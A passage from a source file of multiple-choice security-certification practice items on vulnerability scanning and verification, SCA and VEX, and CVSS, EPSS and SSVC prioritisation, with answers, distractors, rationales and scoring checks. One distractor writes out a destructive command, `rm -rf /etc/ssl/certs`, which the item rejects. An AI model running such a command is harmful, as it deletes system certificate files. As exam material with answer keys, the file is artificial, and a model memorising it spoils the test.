      'memory forensics occurs after an endpoint incident rather than pre-deploy IaC gating.',
      'ICS Modbus scanning probes industrial controllers rather than cloud Terraform templates.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A vulnerability scanner flags `SSL Medium Strength Cipher Suites Supported (SWEET32 — 3DES)` on TCP port `3389` of an internal Windows Server. Which safe command lets the analyst independently validate the exact TLS ciphers offered on port `3389` without running an exploit?',
    answer: '`nmap --script ssl-enum-ciphers -p 3389 <target_ip>` (or `openssl s_client`).',
    distractors: [
      '`rm -rf /etc/ssl/certs` on the analyst workstation.',
      '`ping -c 4 <target_ip>` over ICMP Echo.',
      '`nslookup -type=TXT <target_ip>` against public DNS.',
    ],
    rationale: 'Nmap\'s non-destructive `ssl-enum-ciphers` NSE script (or `openssl s_client -connect ip:3389 -cipher 3DES` / `testssl.sh`) performs standard TLS `ClientHello` handshakes to enumerate exact protocol versions (`TLS 1.0/1.1/1.2/1.3`) and supported cipher suites (`3DES`, `RC4`) to confirm or refute the finding.',
    wrongReasons: [
      'deleting local CA certificates on the analyst workstation breaks local tools without testing the remote server.',
      'ICMP `ping` operates at Layer 3 and never negotiates TLS cipher suites on TCP 3389.',
      'DNS `TXT` lookups query domain records rather than probing RDP TLS handshakes.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'An SCA scan flags `CVE-2026-9999` (`CVSS 9.1`) in an image-parsing C library bundled inside a Node.js package. However, reachability analysis proves the application imports **only** the package\'s date-formatting helper and never loads or invokes the vulnerable TIFF parser function, and the vendor is preparing an VEX advisory. Which machine-readable standard communicates `"not_affected (vulnerable_code_not_in_execute_path)"` alongside an SBOM?',
    answer: 'Vulnerability Exploitability eXchange (`VEX` — e.g., CycloneDX VEX / CSAF).',
    distractors: [
      'Simple Mail Transfer Protocol (`SMTP` RFC 5321).',
      'Border Gateway Protocol (`BGP-4` RFC 4271).',
      'Challenge-Handshake Authentication Protocol (`MS-CHAPv2`).',
    ],
    rationale: '**VEX** (Vulnerability Exploitability eXchange) pairs with SBOMs to attest machine-readably whether a component CVE is `affected`, `fixed`, `under_investigation`, or `not_affected` (with standardized justifications like `vulnerable_code_not_in_execute_path`), cutting wasted patching churn on unreachable code.',
    wrongReasons: [
      'SMTP is an email transport protocol unrelated to SBOM exploitability attestations.',
      'BGP exchanges internet autonomous-system routes rather than CVE reachability status.',
      'MS-CHAPv2 is a legacy PPP authentication protocol.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A sysadmin closes Jira ticket `VULN-402` ("Apache Tomcat RCE patched") after running an Ansible playbook on Friday evening. What MUST happen before the vulnerability management platform marks `VULN-402` **Verified / Closed**?',
    answer: 'Run an automated credentialed verification rescan confirming the patched version and service restart.',
    distractors: [
      'Accept the sysadmin\'s Slack thumbs-up emoji as final cryptographic proof.',
      'Wait twelve months for the next annual compliance audit.',
      'Delete the server\'s IP address from the vulnerability scanner permanently.',
    ],
    rationale: 'Patches frequently fail silently (disk full, pending OS reboot, old Tomcat JVM process still running in RAM despite updated disk JARs!); a targeted **verification rescan** proves the vulnerability is genuinely remediated in runtime.',
    wrongReasons: [
      'manual chat confirmations miss failed playbooks, unrebooted kernels, and secondary unpatched Tomcat install paths.',
      'waiting a year leaves failed patch rollouts exposed for months while distorting SLA dashboards.',
      'deleting the host from scan scope hides future CVEs and creates a permanent visibility blind spot.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A weekly credentialed scan suddenly drops from averaging `14` findings per Windows server down to `0` findings across `300` servers right after Active Directory rotated the scan service account\'s password! Which scan-report plugin output should the analyst check IMMEDIATELY?',
    answer: 'Credentialed check authentication status (`Credentialed checks: no` / SMB-WMI login failure plugin).',
    distractors: [
      'Celebrate 100% remediation across 300 servers in the monthly executive deck.',
      'Check external BGP peering stability with upstream Tier-1 ISPs.',
      'Inspect laptop battery wear levels across the remote sales team.',
    ],
    rationale: 'When a rotated scan password is not updated in the scanner vault, Nessus/Qualys silently falls back to unauthenticated network checks (`Nessus Plugin 19506: Credentialed checks : no` / `21745` auth failure), causing hundreds of local OS/app CVEs to vanish as **false negatives**!',
    wrongReasons: [
      'claiming 100% remediation without checking authentication health reports massive false negatives to leadership.',
      'external ISP BGP peering has zero impact on internal AD SMB/WMI scan authentication.',
      'laptop battery telemetry is unrelated to server scan credential failures.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Mobile app security testing (`MAST`) inspects an Android `.apk` release and finds hardcoded Firebase admin API secrets inside `strings.xml` plus `android:debuggable="true"` in `AndroidManifest.xml`. Why is `android:debuggable="true"` dangerous in a production App Store build?',
    answer: 'Users or malware via ADB can attach debuggers, dump app memory, and read private sandbox files.',
    distractors: [
      'It forces the smartphone cellular baseband to transmit on 2G GSM only.',
      'It bricks the Android bootloader if the user enables dark mode.',
      'It prevents the app from making HTTPS TLS 1.3 requests.',
    ],
    rationale: 'Shipping `android:debuggable="true"` in `AndroidManifest.xml` allows anyone with USB debugging (`adb shell run-as <pkg>`) to enter the app\'s UID sandbox, extract SQLite/SharedPreferences tokens, and hook methods without rooting the device.',
    wrongReasons: [
      'cellular radio generation selection (`5G/LTE/2G`) is governed by the OS modem rather than app manifest debug flags.',
      'dark-mode UI themes never brick Android bootloaders on debuggable apps.',
      'debuggable builds still perform standard TLS 1.3 requests (and often mistakenly trust user CAs).',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An analyst compares two scan reports of the same `50-server` DMZ: `Scan A` (`external internet scanner`) shows `4` open ports (`443` on 4 load balancers), while `Scan B` (`internal DMZ jump-box credentialed scanner`) shows `88` missing OpenSSL and kernel patches across backend nodes. Why are BOTH views necessary?',
    answer: 'Scan A validates external firewall exposure; Scan B uncovers deep defense-in-depth host patch debt behind the load balancer.',
    distractors: [
      'Scan A is corrupted because load balancers cannot terminate TCP port 443.',
      'Scan B should be discarded because backend DMZ servers can never be reached after a web RCE.',
      'Both scans must return identical CVE counts or the scanner license is invalid.',
    ],
    rationale: 'External unauthenticated scans confirm perimeter firewall/load-balancer controls are blocking direct management ports, while internal credentialed scans uncover vulnerable packages on backend nodes that an attacker would immediately exploit upon landing a single web-tier RCE or SSRF.',
    wrongReasons: [
      'terminating HTTPS on port 443 is the primary job of DMZ reverse proxies and load balancers.',
      'an initial web-app exploit on port 443 lands the attacker directly onto those backend DMZ hosts (`pivoting/LPE`).',
      'external unauthenticated and internal credentialed vantage points intentionally measure complementary layers.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'During fuzzing / DAST of a C++ microservice, feeding a `12,000-byte` HTTP `Authorization` header triggers `SIGSEGV (AddressSanitizer: stack-buffer-overflow on address 0x7ffd...)`. Which underlying C++ coding defect caused this crash, and which compiler/OS defenses make exploitation harder?',
    answer: 'Unbounded memory copy (`strcpy`/`sprintf`); harden with safe bounds-checked APIs plus Stack Canaries, ASLR, and NX/DEP.',
    distractors: [
      'Missing SQL `WHERE` parameterization; harden with `SameSite=Strict` browser cookies.',
      'Expired DNS SOA serial number; harden with SPF `-all` TXT records.',
      'Excessive Kubernetes pod replicas; harden by disabling CPU NX bits.',
    ],
    rationale: 'Copying a `12,000-byte` header into a fixed-size stack buffer without length bounds overwrites adjacent stack frames/saved RIP (`CWE-121`); fixing the code with length-safe primitives (`std::string`/`snprintf`) eliminates the bug, while **Stack Canaries** (`-fstack-protector-strong`), **ASLR/PIE**, and **NX/DEP** thwart arbitrary shellcode execution.',
    wrongReasons: [
      'SQL parameterization and browser cookies address web/DB flaws rather than C++ stack memory corruption.',
      'DNS SOA and SPF records are completely unrelated to process stack-buffer overflows.',
      'disabling the hardware NX (No-Execute) bit makes stack shellcode *easier* to execute, not harder!',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A GraphQL API endpoint (`/graphql`) passed basic REST DAST checks because the scanner only crawled `/index.html`, yet manual testing revealed **GraphQL Introspection** (`__schema`) was enabled in production alongside unthrottled nested queries (`author { posts { author { posts ... } } }`). What two risks do these pose?',
    answer: 'Full hidden schema/mutation reconnaissance plus nested-query CPU denial of service.',
    distractors: [
      'Physical switch MAC-table flooding plus BGP route leaking.',
      'Kernel driver signature bypass plus UEFI Secure Boot erasure.',
      'SMTP open-relay spam forwarding plus Kerberos RC4 downgrade.',
    ],
    rationale: 'Leaving `__schema` introspection public hands attackers every undocumented query, admin mutation, and field type, while missing query-depth/complexity limits lets a single deeply nested circular query exponentially exhaust backend resolvers (`DoS`).',
    wrongReasons: [
      'Layer 7 HTTP GraphQL queries do not flood Layer 2 switch CAM tables or leak BGP routes.',
      'GraphQL schema introspection operates inside the web API layer rather than OS kernel/UEFI rings.',
      'GraphQL resolvers do not turn HTTP APIs into SMTP relays or Kerberos KDCs.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A vulnerability scanner outputs **Informational (`CVSS 0.0`)** findings listing exact `Server: nginx/1.24.0 (Ubuntu)` and `X-Powered-By: PHP/8.1.2` HTTP response headers. Why do security teams still suppress verbose version banners in production?',
    answer: 'Version banners accelerate attacker reconnaissance and targeted CVE exploit selection.',
    distractors: [
      'Removing `X-Powered-By` patches underlying PHP memory-corruption bugs automatically.',
      'HTTP response headers larger than 20 bytes break TLS 1.3 encryption.',
      'PCI DSS requires broadcasting exact patch levels in public HTTP headers.',
    ],
    rationale: 'While hiding `server_tokens` / `expose_php` is defense-in-depth obscurity rather than a substitute for patching, stripping exact version banners denies opportunistic scanners instant fingerprint matching.',
    wrongReasons: [
      'hiding version headers never fixes an unpatched vulnerability—real patching is still required.',
      'TLS 1.3 encrypts arbitrary-length HTTP headers cleanly.',
      'hardening standards recommend suppressing unnecessary version disclosure rather than broadcasting it.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.2', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An organization\'s CI pipeline fails builds whenever `npm audit` flags **any** Low/Medium dev-only (`devDependencies` like `eslint` or `jest` test runners) markdown-regex ReDoS warning that is never bundled into production artifacts, causing developers to bypass security checks. How should AppSec tune SCA gating?',
    answer: 'Gate production runtime dependencies (`--omit=dev`) on High/Critical/KEV/reachable flaws while ticketing dev-only hygiene asynchronously.',
    distractors: [
      'Uninstall SCA scanning completely from all repositories.',
      'Block all software deployments globally whenever any `CVSS 2.1` informational note exists.',
      'Commit `node_modules` directly into public GitHub gists instead.',
    ],
    rationale: 'Distinguishing production-shipped runtime dependencies (`dependencies`) and reachable/high-EPSS flaws from build-time-only test tools (`devDependencies`) prevents developer alert fatigue while keeping strict build-breaking gates on real production supply-chain risks.',
    wrongReasons: [
      'removing SCA leaves production apps completely exposed to critical runtime library CVEs like Log4j or Jackson.',
      'blocking urgent business hotfixes over unreachable `CVSS 2.1` test-runner warnings incentivizes shadow deployments.',
      'uploading `node_modules` to public gists leaks proprietary code and fixes zero dependency risks.',
    ],
  },

  // ================= CYSA2.3 (18 items) =================
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Interpret the CVSS v3.1 vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`. What is its exact Base Score and qualitative severity rating, and what attacker preconditions are required?',
    answer: '`9.8 Critical` — remotely exploitable over the network with low complexity, zero privileges, and zero user interaction.',
    distractors: [
      '`10.0 Critical` — requires local console login (`AV:L`) and victim link click (`UI:R`).',
      '`7.5 High` — impacts confidentiality only with high administrative privileges required.',
      '`6.8 Medium` — requires physical USB access (`AV:P`) to the target motherboard.',
    ],
    rationale: 'With `AV:N` (Network), `AC:L` (Low complexity), `PR:N` (No privileges), `UI:N` (No user interaction), `S:U` (Scope Unchanged), and `C:H/I:H/A:H` (total CIA compromise), the CVSS v3.1 Base Score is **`9.8` (`Critical`, `9.0–10.0`)** (`S:C` raises the same vector to `10.0`).',
    wrongReasons: [
      '`10.0` requires `S:C` (Scope Changed), and `AV:N / UI:N` is the opposite of local console + user interaction.',
      '`7.5 High` corresponds to `C:H/I:N/A:N` (confidentiality-only impact), whereas here `C/I/A` are all High.',
      '`6.8 Medium` corresponds to physical access (`AV:P`), whereas `AV:N` is remotely network-reachable.',
    ],
    verify: () => computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 9.8,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Why does changing `S:U` (Scope Unchanged) to `S:C` (Scope Changed) in `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` elevate the Base Score from `9.8` to `10.0`?',
    answer: 'Exploiting the vulnerable component compromises resources governed by a separate security authority (e.g., guest VM -> host hypervisor).',
    distractors: [
      '`S:C` indicates the vendor source code was modified on GitHub within 24 hours.',
      '`S:C` means at least ten user clicks are required to trigger the payload.',
      '`S:C` denotes that Symmetric Cryptography (`AES-256`) is enabled on disk.',
    ],
    rationale: 'In CVSS v3.1, **Scope Changed (`S:C`)** applies whenever the vulnerable software component (`guest VM driver`, `web server reflecting XSS`, `container runtime`) causes Confidentiality, Integrity, or Availability impact in a *different* security scope (`host hypervisor`, `victim browser origin`, `host Linux kernel`), applying the `1.08x` scope multiplier up to `10.0`.',
    wrongReasons: [
      '`S:C` stands for Scope: Changed across security boundaries, not source-code commit recency.',
      'user interaction is represented by `UI:R`, not `S:C`.',
      '`S:C` has nothing to do with disk encryption algorithms.',
    ],
    verify: () => computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'C', C: 'H', I: 'H', A: 'H' }) === 10.0,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'An analyst can emergency-patch **one** server tonight. Compare four open findings:\n- **Host 1** (Public VPN Concentrator): `CVSS 7.8`, `EPSS 0.95`, **in CISA KEV**\n- **Host 2** (Isolated QA Lab VM): `CVSS 9.8`, `EPSS 0.008`, not in KEV\n- **Host 3** (Internal Print Server): `CVSS 8.8`, `EPSS 0.02`, `AV:A`, not in KEV\n- **Host 4** (Offline Build Laptop): `CVSS 9.3`, `EPSS 0.01`, `UI:R`, not in KEV\nWhich host MUST be patched tonight?',
    answer: 'Host 1 (`Public VPN Concentrator` — active CISA KEV exploitation + `0.95` EPSS + internet-facing perimeter).',
    distractors: [
      'Host 2 (`Isolated QA Lab VM` — highest numeric CVSS `9.8` Base Score).',
      'Host 4 (`Offline Build Laptop` — second-highest numeric CVSS `9.3` score).',
      'Host 3 (`Internal Print Server` — adjacent L2 network vector `AV:A`).',
    ],
    rationale: 'Threat-informed prioritization (`SSVC` / risk-based VM) puts confirmed active wild exploitation (**CISA KEV**) + 95% 30-day exploitation probability (**EPSS 0.95**) on an **internet-facing perimeter VPN** (`Host 1`) far ahead of unexploited isolated lab/internal CVEs regardless of raw CVSS Base numbers.',
    wrongReasons: [
      'Host 2 sits in an isolated QA lab with `0.8%` exploit probability and zero active campaigns.',
      'Host 4 is offline, requires user interaction (`UI:R`), and has a `1%` EPSS probability.',
      'Host 3 requires local Layer 2 adjacency (`AV:A`) and is not actively exploited.',
    ],
    verify: () => (7.8 * 0.95) > (9.8 * 0.008) && (7.8 * 0.95) > (8.8 * 0.02),
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'In CVSS v3.1 qualitative severity ratings, into which exact numeric ranges do **Low**, **Medium**, **High**, and **Critical** fall?',
    answer: 'Low `0.1–3.9`, Medium `4.0–6.9`, High `7.0–8.9`, Critical `9.0–10.0`.',
    distractors: [
      'Low `0.1–2.5`, Medium `2.6–5.0`, High `5.1–7.5`, Critical `7.6–10.0`.',
      'Low `1.0–4.9`, Medium `5.0–7.9`, High `8.0–9.4`, Critical `9.5–10.0`.',
      'Low `0.0–3.0`, Medium `3.1–6.0`, High `6.1–8.5`, Critical `8.6–10.0`.',
    ],
    rationale: 'Official FIRST / NIST NVD CVSS v3.1 (and v4.0) qualitative severity bands map `0.0 = None`, `0.1–3.9 = Low`, `4.0–6.9 = Medium`, `7.0–8.9 = High`, and `9.0–10.0 = Critical`.',
    wrongReasons: [
      'splitting 10 into four equal 2.5-point quartiles is not the FIRST CVSS v3.1 specification.',
      'starting High at 8.0 and Critical at 9.5 misclassifies 7.0-7.9 High and 9.0-9.4 Critical CVEs.',
      '`0.0` is strictly `None` (not `Low`), and Critical begins at `9.0`, not `8.6`.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Examine `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (`8.8 High`). What does **`AV:A` (Attack Vector: Adjacent)** tell the SOC about network reachability?',
    answer: 'The attacker must share the same local physical/logical Layer 2 domain (Wi-Fi SSID, Bluetooth, ARP/VLAN subnet)—it cannot be routed across the internet.',
    distractors: [
      'The attacker must hold Domain Administrator (`PR:H`) credentials first.',
      'The exploit works from any remote continent over routed IPv4 BGP.',
      'The attacker must unsolder the SPI flash chip physically (`AV:P`).',
    ],
    rationale: '`AV:A` (Adjacent Network) applies to flaws limited to local link/broadcast domains (such as Wi-Fi WPA2 KRACK, ARP/NDP, Bluetooth, or local switch VLAN protocols) that cannot be exploited across Layer 3 routers from the open internet (`AV:N`).',
    wrongReasons: [
      '`PR:N` explicitly specifies *zero* privileges are required once on the adjacent Layer 2 segment.',
      'routed internet-wide reachability corresponds to `AV:N` (Network), not `AV:A`.',
      'hands-on hardware manipulation corresponds to `AV:P` (Physical), not `AV:A`.',
    ],
    verify: () => computeCvss31Base({ AV: 'A', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 8.8,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'What does an **EPSS (Exploit Prediction Scoring System)** score of `0.87` with a `99th percentile` rank signify for `CVE-2026-4410`?',
    answer: 'An estimated 87% probability of wild exploitation within the next 30 days, higher than 99% of all scored CVEs.',
    distractors: [
      '87% of Fortune 500 servers have already been destroyed by `CVE-2026-4410`.',
      'An intrinsic CVSS Base Score of `8.7 out of 10.0` calculated by NVD.',
      'A guarantee that patching `CVE-2026-4410` takes 87 minutes of downtime.',
    ],
    rationale: 'Maintained by FIRST.org, **EPSS** outputs a daily machine-learning probability (`0.00–1.00`) that a CVE will observe exploitation activity in the wild over the next **30 days**, plus its relative percentile across the entire CVE corpus.',
    wrongReasons: [
      'EPSS estimates 30-day *probability of exploitation activity occurring*, not the percentage of enterprises breached.',
      'EPSS is a `0–1` probability metric completely distinct from `0–10` CVSS severity scores.',
      'EPSS models adversary exploit likelihood and never estimates maintenance window duration.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'How did **CVSS v4.0** refine the v3.1 `Scope (S:U/S:C)` and `Temporal` metric groups to give SOC analysts sharper scoring clarity?',
    answer: 'Replaced `Scope` with explicit **Vulnerable System (`VC/VI/VA`)** vs **Subsequent System (`SC/SI/SA`)** impacts, and renamed `Temporal` to **Threat (`CVSS-BT`)**.',
    distractors: [
      'Expanded the numeric scale from `0–10` to `100–900` and removed Attack Vector.',
      'Eliminated Environmental asset criticality metrics (`CR/IR/AR`) completely.',
      'Merged Confidentiality, Integrity, and Availability into a single `Impact: Yes/No` flag.',
    ],
    rationale: 'CVSS v4.0 retired the coarse binary `Scope` toggle in favor of separate CIA impact metrics on the **Vulnerable System (`VC/VI/VA`)** and **Subsequent System(s) (`SC/SI/SA`)**, added `Attack Requirements (AT)`, renamed `Temporal` to **Threat** (`Exploit Maturity`), and introduced nomenclature (`CVSS-B`, `CVSS-BT`, `CVSS-BE`, `CVSS-BTE`).',
    wrongReasons: [
      'CVSS v4.0 retains the `0.0–10.0` scale and `Attack Vector (AV)` metric.',
      'CVSS v4.0 *enhances* Environmental tailoring (`CR/IR/AR` and modified metrics) in `CVSS-BE`/`CVSS-BTE`.',
      'v4.0 splits CIA into *six* granular impact metrics (`VC/VI/VA` + `SC/SI/SA`) rather than collapsing them.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A software CVE carries `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` (`Base = 7.5 High`). On a non-sensitive internal test sandbox holding only public mock data (`Confidentiality Requirement CR:Low`) with network access blocked (`MAV:Local`), what happens when the analyst computes the **CVSS Environmental Score**?',
    answer: 'The Environmental Score drops substantially (down into Low/Medium) to reflect local-only access and low data sensitivity.',
    distractors: [
      'The official NVD Base Score is permanently overwritten for all global users.',
      'The Environmental Score automatically jumps to `10.0 Critical`.',
      'CVSS forbids adjusting scores for asset criticality or network controls.',
    ],
    rationale: 'CVSS **Environmental metrics** (`CR`, `IR`, `AR` + Modified Base metrics `MAV`, `MPR`, etc.) tailor intrinsic Base severity to a specific organization\'s compensating controls and asset business value without altering the immutable vendor Base Score.',
    wrongReasons: [
      'Base Scores reflect intrinsic software properties globally; Environmental Scores are local to the enterprise asset.',
      'lowering `CR` to `Low` and restricting `MAV` from `Network` to `Local` *reduces* risk rather than raising it to `10.0`.',
      'tailoring scores to local controls and CIA requirements is the exact purpose of the CVSS Environmental metric group.',
    ],
    verify: () => computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' }) === 7.5,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Compare `CVE-2026-1111` (`Common Vulnerabilities and Exposures`) against `CWE-89` (`Common Weakness Enumeration`). What is the distinction between **CVE** and **CWE**?',
    answer: 'CVE identifies a specific disclosed flaw in a specific product/version; CWE classifies the underlying software weakness type (`SQL Injection`).',
    distractors: [
      'CVE scores severity from 0 to 10; CWE lists actively exploited ransomware gangs.',
      'CVE names hardware vendor strings; CWE transports encrypted syslog feeds.',
      'CVE applies only to Windows OS; CWE applies only to Linux kernels.',
    ],
    rationale: 'MITRE **CVE** assigns unique IDs to concrete product vulnerability instances (e.g., a specific SQLi in BillingPortal 4.2), whereas **CWE** provides the root-cause taxonomy of software/hardware weakness classes (`CWE-89` SQLi, `CWE-79` XSS, `CWE-787` Out-of-bounds Write).',
    wrongReasons: [
      'CVSS (not CVE) scores `0–10`, and CISA KEV / MITRE ATT&CK catalog exploited CVEs and threat groups.',
      'CPE names vendor/product platforms and TLS/RELP transports syslog.',
      'both CVE and CWE are completely OS- and vendor-agnostic.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Consider `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (`7.8 High` on Linux `sudo` or Windows kernel win32k). Even though `AV:L` cannot be exploited directly from the internet, why must internet-facing web servers still patch `AV:L` privilege-escalation bugs promptly?',
    answer: 'Attackers chain a low-privilege web RCE/webshell (`www-data`) with `AV:L` local privilege escalation to gain `root`!',
    distractors: [
      '`AV:L` stands for `"Attack Vector: LAN-and-Internet"` in CVSS v3.1.',
      'Local kernel bugs automatically open public BGP routes on perimeter routers.',
      'Web browsers execute Linux kernel `sudo` binaries directly over HTTP GET.',
    ],
    rationale: 'Real-world intrusions chain vulnerabilities: an initial web flaw (`SSRF`, file upload, deserialization) lands an unprivileged `www-data` or `iis apppool` shell, and an unpatched `AV:L / PR:L` Local Privilege Escalation (LPE) immediately hands the intruder `root` / `SYSTEM` to dump credentials and disable EDR.',
    wrongReasons: [
      '`AV:L` strictly means `Local` access (shell, local session, or local file read/execution).',
      'endpoint kernel LPEs do not reconfigure upstream ISP BGP routers.',
      'remote browsers cannot invoke local server binaries without first achieving server-side code execution.',
    ],
    verify: () => computeCvss31Base({ AV: 'L', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 7.8,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'In CVSS v3.1 **Temporal** metrics, a newly published vulnerability jumps from `Exploit Code Maturity: Proof-of-Concept (E:P)` to `Functional / High (E:F / E:H)` when a reliable one-click Metasploit/Nuclei module is released publicly. How should the SOC react?',
    answer: 'Escalate remediation priority immediately because turnkey weaponization lowers attacker skill barriers.',
    distractors: [
      'Downgrade priority because public exploit code proves researchers fixed the bug.',
      'Wait until CVSS Base Score changes to `11.0` in the NVD feed.',
      'Close all open tickets for that CVE because Temporal scores never exceed Base.',
    ],
    rationale: 'While CVSS Temporal multipliers are `<= 1.0` relative to the worst-case Base assumption (`E:X = Not Defined = 1.0`), moving from theoretical/PoC (`0.91–0.94`) to turnkey `Functional/High` (`0.97–1.00`) signals imminent mass automated scanning—triggering accelerated emergency SLA patching!',
    wrongReasons: [
      'public Metasploit/Nuclei templates trigger mass opportunistic exploitation within hours, raising urgency.',
      'CVSS scores cap at `10.0`, and waiting during active weaponization invites compromise.',
      'Temporal math capping at Base never justifies closing an unpatched actively weaponized CVE.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'Using CISA / CERT/CC **Stakeholder-Specific Vulnerability Categorization (SSVC)** decision trees (`Exploitation: Active`, `Automatable: Yes`, `Technical Impact: Total`, `Mission/Well-Being Impact: High`), which SSVC action outcome is prescribed?',
    answer: '**Act** (drop routine work and remediate/mitigate immediately via emergency out-of-cycle response).',
    distractors: [
      '**Track** (remediate during routine quarterly maintenance windows).',
      '**Track*** (monitor closely without scheduling out-of-band action).',
      '**Attend** (address sooner than standard SLA without emergency all-hands drop).',
    ],
    rationale: 'SSVC replaces opaque numeric averages with transparent decision outcomes (`Track`, `Track*`, `Attend`, **`Act`**); when exploitation is **Active**, **Automatable**, **Total** technical impact, and **High** mission impact, SSVC outputs **`Act`**—requiring immediate emergency remediation.',
    wrongReasons: [
      '`Track` applies to unexploited (`None`), non-automatable low-impact CVEs handled in routine patch cycles.',
      '`Track*` watches high-impact unexploited flaws closely rather than responding to active wormable exploitation.',
      '`Attend` is one tier below `Act` (e.g., PoC or lower mission impact), whereas active + automatable + high mission = `Act`.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Compare two Reflected XSS vs Stored Admin RCE CVSS v3.1 vectors:\n- Vector 1: `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`\n- Vector 2: `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`\nWhat are their exact CVSS v3.1 Base Scores?',
    answer: 'Vector 1 = `6.1 Medium`; Vector 2 = `7.2 High`.',
    distractors: [
      'Vector 1 = `9.8 Critical`; Vector 2 = `4.3 Medium`.',
      'Vector 1 = `3.1 Low`; Vector 2 = `9.9 Critical`.',
      'Vector 1 = `7.2 High`; Vector 2 = `6.1 Medium`.',
    ],
    rationale: 'Reflected XSS (`AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`) computes to **`6.1 Medium`** (victim clicks link `UI:R`, script runs in browser origin `S:C` with partial DOM impact `C:L/I:L`), whereas authenticated Admin RCE (`PR:H`, `S:U`, `C:H/I:H/A:H`) computes to **`7.2 High`** (`9.1 Critical` if `S:C`!).',
    wrongReasons: [
      '`9.8` requires `UI:N` + `C:H/I:H/A:H`, and `PR:H` full RCE is `7.2`, not `4.3`.',
      '`S:C` with `C:L/I:L` is `6.1 Medium` (not `3.1 Low`), and `PR:H` with `S:U` is `7.2` (`S:C` is `9.1`, not `9.9`).',
      'this reverses Vector 1 (`6.1`) and Vector 2 (`7.2`).',
    ],
    verify: () =>
      computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'R', S: 'C', C: 'L', I: 'L', A: 'N' }) === 6.1 &&
      computeCvss31Base({ AV: 'N', AC: 'L', PR: 'H', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 7.2,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'In `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N` (`7.4 High`), what real-world condition typically causes **`AC:H` (Attack Complexity: High)**?',
    answer: 'Exploitation depends on winning a narrow timing race condition, bypassing ASLR entropy, or positioning an active MITM.',
    distractors: [
      'The vulnerability can be exploited reliably in one curl command 100% of the time.',
